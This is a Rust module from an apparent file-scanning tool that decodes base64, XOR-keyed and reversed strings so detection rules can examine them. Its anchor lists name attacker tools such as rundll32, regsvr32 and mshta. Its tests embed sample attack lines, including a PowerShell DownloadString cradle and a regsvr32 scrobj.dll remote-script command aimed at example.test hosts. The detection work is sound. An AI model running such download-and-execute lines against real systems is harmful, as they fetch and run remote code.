//! Decoders that recover obfuscated strings for the rule pool.
//!
//! 1. **base64**: every run of 24 or more base64 characters is tried at each
//!    of its first nine offsets, because a blob glued to other text
//!    (`HEADER<b64>`) is out of alignment. The first offset that decodes to
//!    mostly printable text wins. When none does, the run is decoded at each
//!    of the four alignments and every stretch of text in the result is
//!    kept, plain or UTF-16LE: a payload behind an alphabet table, a path or
//!    a name is still found, and so is an encoded PowerShell command.
//! 2. **single-byte XOR**: a crib-drag for common prefixes (`http://`,
//!    `C:\Users`, ...) under all 255 keys, plus a sweep of every key that
//!    keeps each printable run holding a structural anchor (`://`, `.exe`,
//!    `Global\`, ...). The anchor keeps noise out. Both are one pass over
//!    the file: every crib, and every anchor, under every key is a pattern
//!    of one automaton.
//! 3. **reversed runs**: printable runs that contain an anchor when read
//!    backwards.
//!
//! The output is capped, deduplicated, and fed to the same pattern rules as
//! the plain strings.

use crate::strings::{printable_runs, utf16le_runs_at};
use crate::util::{is_printable, offset_in};
use aho_corasick::AhoCorasick;
use std::collections::HashSet;
use std::sync::LazyLock;

/// Most strings a single file can add to the pool.
pub const MAX_OUTPUT: usize = 400;
/// Decoded strings are cut to this many characters.
pub const MAX_LEN: usize = 200;
/// Files up to this size get the full XOR sweep.
pub const SWEEP_LIMIT: usize = 256 * 1024;
/// Upper bound on anchor hits examined by the sweep; a guard against
/// pathological input.
const MAX_SWEEP_HITS: usize = 2_000_000;

const MIN_B64: usize = 24;
/// A stretch of decoded text this long is kept when the bytes around it are
/// not text. By chance, bytes that are not text read as this much of it
/// about once in ten million tries.
const MIN_INNER: usize = 16;
/// The same for UTF-16LE text, in characters.
const MIN_INNER_WIDE: usize = 8;
const MIN_RUN: usize = 12;
const CRIB_WINDOW: usize = 260;
const CRIB_LEAD: usize = 16;
/// Upper bound on crib hits examined per file; a guard against pathological input.
const MAX_CRIB_HITS: usize = 200_000;

const CRIBS: [&[u8]; 9] = [
    b"http://",
    b"https://",
    b"C:\\Users",
    b"Global\\",
    b"cmd.exe",
    b"powershell",
    b".pdb",
    b"\\Device",
    b"SOFTWARE\\",
];

const ANCHORS: [&[u8]; 22] = [
    b"://",
    b":\\",
    b".exe",
    b".dll",
    b".pdb",
    b".sys",
    b".scr",
    b".local",
    b".com/",
    b".com\\",
    b".net/",
    b"\\Device",
    b"\\Users",
    b"\\Program",
    b"Global\\",
    b"Local\\",
    b"cmd.exe",
    b"powershell",
    b"rundll32",
    b"regsvr32",
    b"schtasks",
    b"mshta",
];

static ANCHOR: LazyLock<AhoCorasick> =
    LazyLock::new(|| AhoCorasick::new(ANCHORS).expect("anchor automaton"));

/// Every crib under every key 1..=255, as one automaton. Pattern `i` is
/// crib `i % CRIBS.len()` under key `i / CRIBS.len() + 1`.
static XOR_CRIBS: LazyLock<AhoCorasick> = LazyLock::new(|| {
    let mut patterns: Vec<Vec<u8>> = Vec::with_capacity(255 * CRIBS.len());
    for key in 1..=255u8 {
        for crib in CRIBS {
            patterns.push(crib.iter().map(|b| b ^ key).collect());
        }
    }
    AhoCorasick::new(&patterns).expect("crib automaton")
});

/// Every anchor under every key 1..=255, as one automaton. Pattern `i` is
/// anchor `i % ANCHORS.len()` under key `i / ANCHORS.len() + 1`.
static XOR_ANCHORS: LazyLock<AhoCorasick> = LazyLock::new(|| {
    let mut patterns: Vec<Vec<u8>> = Vec::with_capacity(255 * ANCHORS.len());
    for key in 1..=255u8 {
        for anchor in ANCHORS {
            patterns.push(anchor.iter().map(|b| b ^ key).collect());
        }
    }
    AhoCorasick::new(&patterns).expect("anchor sweep automaton")
});

fn has_anchor(run: &[u8]) -> bool {
    ANCHOR.is_match(run)
}

/// How a decoder got a string out of the file's bytes.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum How {
    Base64,
    /// Every byte XORed with this key.
    Xor(u8),
    Reversed,
}

impl How {
    /// The decoder in words, to follow "text".
    pub fn words(self) -> String {
        match self {
            How::Base64 => "decoded from base64".to_string(),
            How::Xor(key) => format!("decoded with the one-byte XOR key 0x{key:02X}"),
            How::Reversed => "read backwards".to_string(),
        }
    }
}

/// One string a decoder rebuilt, and the bytes of the file it read to do so.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Decoded {
    pub text: String,
    pub how: How,
    /// The bytes the decoder read: their offset in the file and their count.
    pub offset: usize,
    pub len: usize,
}

struct Collector {
    seen: HashSet<Vec<u8>>,
    out: Vec<Decoded>,
}

impl Collector {
    /// Keep `text`, which `how` rebuilt from the `len` bytes at `offset`.
    fn add(&mut self, text: &[u8], how: How, offset: usize, len: usize) {
        if text.is_empty() || self.seen.contains(text) {
            return;
        }
        self.seen.insert(text.to_vec());
        let cut = &text[..text.len().min(MAX_LEN)];
        let text = cut
            .iter()
            .map(|&b| {
                if is_printable(b) || matches!(b, b'\t' | b'\n' | b'\r') {
                    b as char
                } else {
                    '?'
                }
            })
            .collect();
        self.out.push(Decoded {
            text,
            how,
            offset,
            len,
        });
    }
}

/// Strict base64 decoding of an unpadded body whose length is a multiple of 4.
fn b64_decode(body: &[u8]) -> Option<Vec<u8>> {
    fn val(c: u8) -> Option<u32> {
        match c {
            b'A'..=b'Z' => Some(u32::from(c - b'A')),
            b'a'..=b'z' => Some(u32::from(c - b'a') + 26),
            b'0'..=b'9' => Some(u32::from(c - b'0') + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    }
    if !body.len().is_multiple_of(4) {
        return None;
    }
    let mut out = Vec::with_capacity(body.len() / 4 * 3);
    for quad in body.as_chunks::<4>().0 {
        let n =
            (val(quad[0])? << 18) | (val(quad[1])? << 12) | (val(quad[2])? << 6) | val(quad[3])?;
        out.extend_from_slice(&[(n >> 16) as u8, (n >> 8) as u8, n as u8]);
    }
    Some(out)
}

fn is_b64_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'+' || b == b'/'
}

fn printable_ratio(bytes: &[u8]) -> f64 {
    bytes.iter().filter(|&&b| is_printable(b)).count() as f64 / bytes.len().max(1) as f64
}

/// A run decoded from its character `skip` on. With `padded`, the one or
/// two bytes of a last group that `=` filled up are decoded too.
fn decode_from(run: &[u8], skip: usize, padded: bool) -> Vec<u8> {
    fn val(c: u8) -> u32 {
        match c {
            b'A'..=b'Z' => u32::from(c - b'A'),
            b'a'..=b'z' => u32::from(c - b'a') + 26,
            b'0'..=b'9' => u32::from(c - b'0') + 52,
            b'+' => 62,
            _ => 63,
        }
    }
    let body = run.get(skip..).unwrap_or_default();
    let (whole, tail) = body.split_at(body.len() / 4 * 4);
    let mut out = b64_decode(whole).unwrap_or_default();
    if padded {
        match *tail {
            [a, b] => out.push(((val(a) << 2) | (val(b) >> 4)) as u8),
            [a, b, c] => {
                out.push(((val(a) << 2) | (val(b) >> 4)) as u8);
                out.push(((val(b) << 4) | (val(c) >> 2)) as u8);
            }
            _ => {}
        }
    }
    out
}

fn decode_base64(data: &[u8], c: &mut Collector) {
    let mut at = 0;
    while at < data.len() {
        let start = at;
        while at < data.len() && is_b64_char(data[at]) {
            at += 1;
        }
        if at - start >= MIN_B64 {
            decode_run(&data[start..at], start, data.get(at) == Some(&b'='), c);
        }
        at += 1;
    }
}

/// Decode one run of base64 characters, which starts at `base` of the file.
fn decode_run(run: &[u8], base: usize, padded: bool, c: &mut Collector) {
    // The characters of the run that hold bytes `from..to` of what the run
    // decodes to from its character `skip` on.
    let source = |skip: usize, from: usize, to: usize| {
        let first = skip + from / 3 * 4;
        let end = (skip + to.div_ceil(3) * 4).min(run.len());
        (base + first, end.saturating_sub(first))
    };
    // Offsets 0 to 3 are the four ways a run can be aligned. Offsets 4 to 8
    // are the same again with three or six bytes fewer in front.
    let mut aligned: [Option<Vec<u8>>; 4] = [None, None, None, None];
    for k in 0..=(run.len() - MIN_B64).min(8) {
        if (run.len() - k) / 4 * 4 < MIN_B64 {
            continue;
        }
        let decoded = aligned[k % 4].get_or_insert_with(|| decode_from(run, k % 4, padded));
        let text = decoded.get(k / 4 * 3..).unwrap_or_default();
        if text.len() >= 8 && printable_ratio(text) > 0.85 {
            c.add(text, How::Base64, base + k, run.len() - k);
            return;
        }
    }
    // Not text as a whole. Text may still be in it: behind an alphabet
    // table or a path that is made of the same characters, or as UTF-16LE.
    for (skip, decoded) in aligned.iter_mut().enumerate() {
        let decoded = decoded.get_or_insert_with(|| decode_from(run, skip, padded));
        for stretch in printable_runs(decoded, MIN_INNER) {
            let from = offset_in(decoded, stretch).unwrap_or(0);
            let (offset, len) = source(skip, from, from + stretch.len());
            c.add(stretch, How::Base64, offset, len);
        }
        utf16le_runs_at(decoded, MIN_INNER_WIDE, |from, text| {
            let (offset, len) = source(skip, from, from + text.len() * 2);
            c.add(text, How::Base64, offset, len);
        });
    }
}

fn xor_crib_drag(data: &[u8], c: &mut Collector) {
    // (key, crib, position), then sorted so output order does not depend on
    // where in the file a hit sits relative to hits under other keys.
    let mut hits: Vec<(u8, u8, usize)> = XOR_CRIBS
        .find_overlapping_iter(data)
        .take(MAX_CRIB_HITS)
        .map(|m| {
            let id = m.pattern().as_usize();
            (
                (id / CRIBS.len() + 1) as u8,
                (id % CRIBS.len()) as u8,
                m.start(),
            )
        })
        .collect();
    hits.sort_unstable();
    let mut window = Vec::with_capacity(CRIB_WINDOW);
    for (key, _crib, pos) in hits {
        let lo = pos.saturating_sub(CRIB_LEAD);
        let hi = (lo + CRIB_WINDOW).min(data.len());
        window.clear();
        window.extend(data[lo..hi].iter().map(|b| b ^ key));
        if let Some(run) = printable_runs(&window, MIN_RUN).find(|run| has_anchor(run)) {
            let from = offset_in(&window, run).unwrap_or(0);
            c.add(run, How::Xor(key), lo + from, run.len());
        }
    }
}

/// Every printable run of [`MIN_RUN`] bytes or more, under each key, that
/// holds an anchor. An anchor's bytes are printable, so each one found under
/// a key sits inside exactly one such run: finding the anchors and growing
/// each to its run gives the same runs as decoding the whole file 255 times,
/// in one pass.
fn xor_sweep(data: &[u8], c: &mut Collector) {
    // (key, position), sorted: runs come out key by key, in file order.
    let mut hits: Vec<(u8, usize)> = XOR_ANCHORS
        .find_overlapping_iter(data)
        .take(MAX_SWEEP_HITS)
        .map(|m| {
            (
                (m.pattern().as_usize() / ANCHORS.len() + 1) as u8,
                m.start(),
            )
        })
        .collect();
    hits.sort_unstable();
    let mut run = Vec::new();
    let mut current = 0u8;
    // End of the last run grown under the current key.
    let mut covered = 0usize;
    for (key, pos) in hits {
        if key != current {
            if c.seen.len() > 600 {
                break;
            }
            current = key;
            covered = 0;
        }
        if pos < covered {
            continue; // another anchor of a run already taken
        }
        let printable = |b: &&u8| is_printable(**b ^ key);
        let start = pos - data[..pos].iter().rev().take_while(printable).count();
        let end = pos + data[pos..].iter().take_while(printable).count();
        covered = end;
        if end - start >= MIN_RUN {
            run.clear();
            run.extend(data[start..end].iter().map(|b| b ^ key));
            c.add(&run, How::Xor(key), start, end - start);
        }
    }
}

fn reversed_runs(data: &[u8], c: &mut Collector) {
    let mut rev = Vec::new();
    for run in printable_runs(data, MIN_RUN) {
        rev.clear();
        rev.extend(run.iter().rev());
        if has_anchor(&rev) {
            c.add(
                &rev,
                How::Reversed,
                offset_in(data, run).unwrap_or(0),
                run.len(),
            );
        }
    }
}

/// Run every decoder over `data`; returns at most [`MAX_OUTPUT`] strings,
/// each with the bytes of `data` it was decoded from.
pub fn decode_pools(data: &[u8]) -> Vec<Decoded> {
    let mut c = Collector {
        seen: HashSet::new(),
        out: Vec::new(),
    };
    decode_base64(data, &mut c);
    xor_crib_drag(data, &mut c);
    if data.len() <= SWEEP_LIMIT {
        xor_sweep(data, &mut c);
    }
    reversed_runs(data, &mut c);
    c.out.truncate(MAX_OUTPUT);
    c.out
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The strings alone, as the pool gets them.
    fn decode_pools(data: &[u8]) -> Vec<String> {
        super::decode_pools(data)
            .into_iter()
            .map(|d| d.text)
            .collect()
    }

    fn b64_encode(data: &[u8]) -> String {
        const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in data.chunks(3) {
            let b = [
                chunk[0],
                *chunk.get(1).unwrap_or(&0),
                *chunk.get(2).unwrap_or(&0),
            ];
            let n = (u32::from(b[0]) << 16) | (u32::from(b[1]) << 8) | u32::from(b[2]);
            out.push(T[(n >> 18) as usize & 63] as char);
            out.push(T[(n >> 12) as usize & 63] as char);
            out.push(if chunk.len() > 1 {
                T[(n >> 6) as usize & 63] as char
            } else {
                '='
            });
            out.push(if chunk.len() > 2 {
                T[n as usize & 63] as char
            } else {
                '='
            });
        }
        out
    }

    /// The sweep as first written: decode the whole file under each key.
    /// Slow, and plainly right, so the one-pass sweep is held to it.
    fn xor_sweep_reference(data: &[u8], c: &mut Collector) {
        let mut run = Vec::new();
        for key in 1..=255u8 {
            if c.seen.len() > 600 {
                break;
            }
            run.clear();
            for (at, &b) in data.iter().chain(std::iter::once(&key)).enumerate() {
                // The chained byte decodes to 0x00 and flushes the last run.
                let x = b ^ key;
                if is_printable(x) {
                    run.push(x);
                    continue;
                }
                if run.len() >= MIN_RUN && has_anchor(&run) {
                    c.add(&run, How::Xor(key), at - run.len(), run.len());
                }
                run.clear();
            }
        }
    }

    fn noise(len: usize) -> Vec<u8> {
        // Deterministic non-printable filler.
        (0..len)
            .map(|i| 0x80 | (i as u8).wrapping_mul(37) >> 1)
            .collect()
    }

    #[test]
    fn base64_plain() {
        let mut data = noise(64);
        data.extend(b64_encode(b"http://staging.example.test/gate.php?id=1").bytes());
        data.extend(noise(64));
        let out = decode_pools(&data);
        assert!(
            out.iter()
                .any(|s| s.contains("http://staging.example.test/gate.php")),
            "{out:?}"
        );
    }

    #[test]
    fn base64_glued_to_a_prefix() {
        // "cfg" shifts the blob off its 4-character alignment.
        for prefix in ["c", "cf", "cfg", "HEADER"] {
            let mut data = noise(32);
            data.extend(prefix.bytes());
            data.extend(b64_encode(b"C:\\Users\\builder\\project\\output.exe").bytes());
            data.extend(noise(32));
            let out = decode_pools(&data);
            assert!(
                out.iter().any(|s| s.contains("Users\\builder\\project")),
                "prefix {prefix}: {out:?}"
            );
        }
    }

    #[test]
    fn base64_behind_an_alphabet_table_is_still_decoded() {
        // The table is base64 characters too, so the run is table and
        // payload together, and as a whole it does not decode to text.
        const TABLE: &str = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let payload = b64_encode(b"http://probe.example.test/stage2/payload.bin");
        for lead in [
            TABLE.to_string(),
            format!("x{TABLE}"),
            format!("{TABLE}{TABLE}xyz"),
            b64_encode(&noise(90)),
        ] {
            let mut data = noise(16);
            data.extend(lead.bytes());
            data.extend(payload.bytes());
            data.extend(noise(16));
            let out = decode_pools(&data);
            assert!(
                out.iter()
                    .any(|s| s.contains("http://probe.example.test/stage2/payload.bin")),
                "lead {lead}: {out:?}"
            );
        }
    }

    #[test]
    fn base64_keeps_the_bytes_of_a_padded_last_group() {
        for text in [
            &b"C:\\Users\\builder\\stage\\runs.cmd"[..],
            b"C:\\Users\\builder\\stage\\runit.cmd",
        ] {
            let encoded = b64_encode(text);
            assert!(encoded.ends_with('='), "{encoded}");
            let mut data = noise(16);
            data.extend(encoded.bytes());
            data.extend(noise(16));
            let out = decode_pools(&data);
            let want = String::from_utf8_lossy(text);
            assert!(out.iter().any(|s| s == &*want), "{want}: {out:?}");
        }
    }

    #[test]
    fn base64_of_utf16_text_is_read() {
        // The form `powershell -EncodedCommand` takes.
        let wide: Vec<u8> =
            "IEX (New-Object Net.WebClient).DownloadString('http://probe.example.test/a')"
                .bytes()
                .flat_map(|b| [b, 0])
                .collect();
        let mut data = noise(16);
        data.extend(b64_encode(&wide).bytes());
        data.extend(noise(16));
        let out = decode_pools(&data);
        assert!(
            out.iter()
                .any(|s| s.contains("DownloadString('http://probe.example.test/a')")),
            "{out:?}"
        );
    }

    #[test]
    fn base64_of_binary_is_ignored() {
        let mut data = noise(16);
        data.extend(b64_encode(&noise(60)).bytes());
        data.extend(noise(16));
        assert!(decode_pools(&data).is_empty());
    }

    #[test]
    fn xor_crib_drag_in_a_large_file() {
        // Larger than the sweep limit, so only the crib-drag can find it.
        let mut data = noise(SWEEP_LIMIT + 4096);
        let secret = b"https://updates.example.test/v2/checkin";
        let at = 100_000;
        for key in [0x01u8, 0x5a, 0xff] {
            let at = at + usize::from(key) * 300;
            for (i, b) in secret.iter().enumerate() {
                data[at + i] = b ^ key;
            }
        }
        // One hit per key; the filler around a hit can decode to a few
        // printable bytes, so the strings need not be identical.
        let out = decode_pools(&data);
        let hits = out
            .iter()
            .filter(|s| s.contains("https://updates.example.test/v2/checkin"))
            .count();
        assert!((1..=3).contains(&hits), "{out:?}");
    }

    #[test]
    fn xor_sweep_finds_strings_without_a_crib() {
        let mut data = noise(2048);
        let secret = b"rundll32 payload,EntryPoint";
        for (i, b) in secret.iter().enumerate() {
            data[512 + i] = b ^ 0x33;
        }
        let out = decode_pools(&data);
        assert!(
            out.iter()
                .any(|s| s.contains("rundll32 payload,EntryPoint")),
            "{out:?}"
        );
    }

    #[test]
    fn reversed_run() {
        let mut data = noise(128);
        data.extend("http://mirror.example.test/a.exe".bytes().rev());
        data.extend(noise(128));
        let out = decode_pools(&data);
        assert!(
            out.iter().any(|s| s == "http://mirror.example.test/a.exe"),
            "{out:?}"
        );
    }

    #[test]
    fn output_is_capped_and_deduplicated() {
        let mut data = Vec::new();
        let reversed = |s: String| s.bytes().rev().chain([0]).collect::<Vec<u8>>();
        for i in 0..1000 {
            data.extend(reversed(format!("http://host{i:04}.example.test/a.exe")));
            data.extend(reversed("http://same.example.test/a.exe".to_string()));
        }
        let out = decode_pools(&data);
        assert_eq!(out.len(), MAX_OUTPUT);
        assert_eq!(out.iter().filter(|s| s.contains("http://same.")).count(), 1);
    }

    #[test]
    fn plain_text_yields_nothing() {
        let data = b"the quick brown fox jumps over the lazy dog, repeatedly and at length";
        assert!(decode_pools(data).is_empty());
    }

    /// Deterministic bytes with a mix of printable and binary stretches.
    fn mixed(len: usize, seed: u64) -> Vec<u8> {
        let mut x = seed | 1;
        (0..len)
            .map(|i| {
                x ^= x << 13;
                x ^= x >> 7;
                x ^= x << 17;
                let b = (x >> 24) as u8;
                // Printable stretches make long runs under small keys.
                if (i / 97) % 3 == 0 {
                    0x20 + b % 0x5f
                } else {
                    b
                }
            })
            .collect()
    }

    #[test]
    fn one_pass_sweep_equals_the_reference_sweep() {
        let secrets: [&[u8]; 5] = [
            b"rundll32 payload,EntryPoint",
            b"https://updates.example.test/v2/checkin",
            b"C:\\Users\\builder\\project\\output.exe",
            b"Global\\shingan-test-mutex-name",
            b"regsvr32 /s /u /i:http://a.example.test/x scrobj.dll",
        ];
        for seed in 1..=12u64 {
            let mut data = mixed(6000 + seed as usize * 911, seed);
            for (n, secret) in secrets.iter().enumerate() {
                let key = (seed as u8).wrapping_mul(29).wrapping_add(n as u8 * 53) | 1;
                let at = 300 + n * 1000 + seed as usize * 7;
                for (i, b) in secret.iter().enumerate() {
                    data[at + i] = b ^ key;
                }
            }
            // A run that reaches the end of the file, and one at its start.
            let tail = data.len() - 20;
            for (i, b) in b"cmd.exe /c echo done".iter().enumerate() {
                data[tail + i] = b ^ 0x41;
                data[i] = b ^ 0x7f;
            }
            let collect = |sweep: fn(&[u8], &mut Collector)| {
                let mut c = Collector {
                    seen: HashSet::new(),
                    out: Vec::new(),
                };
                sweep(&data, &mut c);
                c.out
            };
            let fast = collect(xor_sweep);
            assert_eq!(fast, collect(xor_sweep_reference), "seed {seed}");
            assert!(fast.len() >= secrets.len(), "seed {seed}: {fast:?}");
        }
    }

    /// The bytes of `data` a decoded string says it was read from.
    fn read_from<'a>(data: &'a [u8], d: &Decoded) -> &'a [u8] {
        &data[d.offset..d.offset + d.len]
    }

    #[test]
    fn each_decoded_string_names_the_file_bytes_it_was_read_from() {
        let url = "http://decoded.example.test/payload.exe";
        let mut data = noise(40);
        // Base64, glued to a header so the run is out of alignment.
        let b64_at = data.len() + 3;
        let b64 = b64_encode(url.as_bytes());
        data.extend(b"HDR");
        data.extend(b64.bytes());
        data.extend(noise(20));
        let xor_at = data.len();
        let keyed = "http://keyed.example.test/second.exe";
        data.extend(keyed.bytes().map(|b| b ^ 0x5a));
        data.extend(noise(20));
        let rev_at = data.len();
        data.extend("C:\\Users\\builder\\loader.exe".bytes().rev());
        data.extend(noise(8));

        let out = super::decode_pools(&data);
        let by = |how: How| {
            out.iter()
                .find(|d| d.how == how)
                .unwrap_or_else(|| panic!("{how:?}: {out:?}"))
        };

        let b = by(How::Base64);
        assert_eq!(b.text, url);
        // The run starts at the header; the decoder read it from where it
        // lines up, to its end.
        assert!(b.offset >= b64_at - 3 && b.offset <= b64_at, "{b:?}");
        assert_eq!(b.offset + b.len, b64_at + b64.trim_end_matches('=').len());
        assert!(read_from(&data, b).iter().copied().all(is_b64_char));

        let x = by(How::Xor(0x5a));
        assert_eq!(x.text, keyed);
        assert_eq!((x.offset, x.len), (xor_at, keyed.len()));
        let plain: Vec<u8> = read_from(&data, x).iter().map(|b| b ^ 0x5a).collect();
        assert_eq!(plain, keyed.as_bytes());

        let r = by(How::Reversed);
        assert_eq!(r.text, "C:\\Users\\builder\\loader.exe");
        assert_eq!((r.offset, r.len), (rev_at, r.text.len()));
        let back: Vec<u8> = read_from(&data, r).iter().rev().copied().collect();
        assert_eq!(back, r.text.as_bytes());
    }

    #[test]
    fn a_string_inside_decoded_bytes_names_the_characters_that_hold_it() {
        // Not text as a whole: a path sits between bytes that are not text.
        let mut raw = noise(40);
        raw.extend(b"C:\\ProgramData\\stage\\drop.dll");
        raw.extend(noise(40));
        let mut data = noise(16);
        let at = data.len();
        let b64 = b64_encode(&raw);
        data.extend(b64.bytes());
        data.extend(noise(16));

        let out = super::decode_pools(&data);
        let d = out
            .iter()
            .find(|d| d.text.contains("drop.dll"))
            .unwrap_or_else(|| panic!("{out:?}"));
        assert_eq!(d.how, How::Base64);
        // The characters named are in the run, on a four-character boundary,
        // and decode to bytes that hold the string.
        assert!(
            d.offset >= at && d.offset + d.len <= at + b64.len(),
            "{d:?}"
        );
        assert_eq!((d.offset - at) % 4, 0);
        let decoded = decode_from(read_from(&data, d), 0, false);
        assert!(
            decoded
                .windows(d.text.len())
                .any(|w| w == d.text.as_bytes()),
            "{decoded:?}"
        );
    }

    #[test]
    fn sweep_stops_when_enough_was_collected() {
        // More than 600 distinct runs under key 1, then one under key 2 that
        // neither sweep reaches.
        let mut data = Vec::new();
        for i in 0..700 {
            data.extend(
                format!("http://host{i:04}.example.test/")
                    .bytes()
                    .map(|b| b ^ 1),
            );
            data.push(0x80);
        }
        data.extend(b"http://last.example.test/key-two".iter().map(|b| b ^ 2));
        let collect = |sweep: fn(&[u8], &mut Collector)| {
            let mut c = Collector {
                seen: HashSet::new(),
                out: Vec::new(),
            };
            sweep(&data, &mut c);
            c.out
        };
        let fast = collect(xor_sweep);
        assert_eq!(fast, collect(xor_sweep_reference));
        assert!(!fast.iter().any(|s| s.text.contains("key-two")));
    }
}
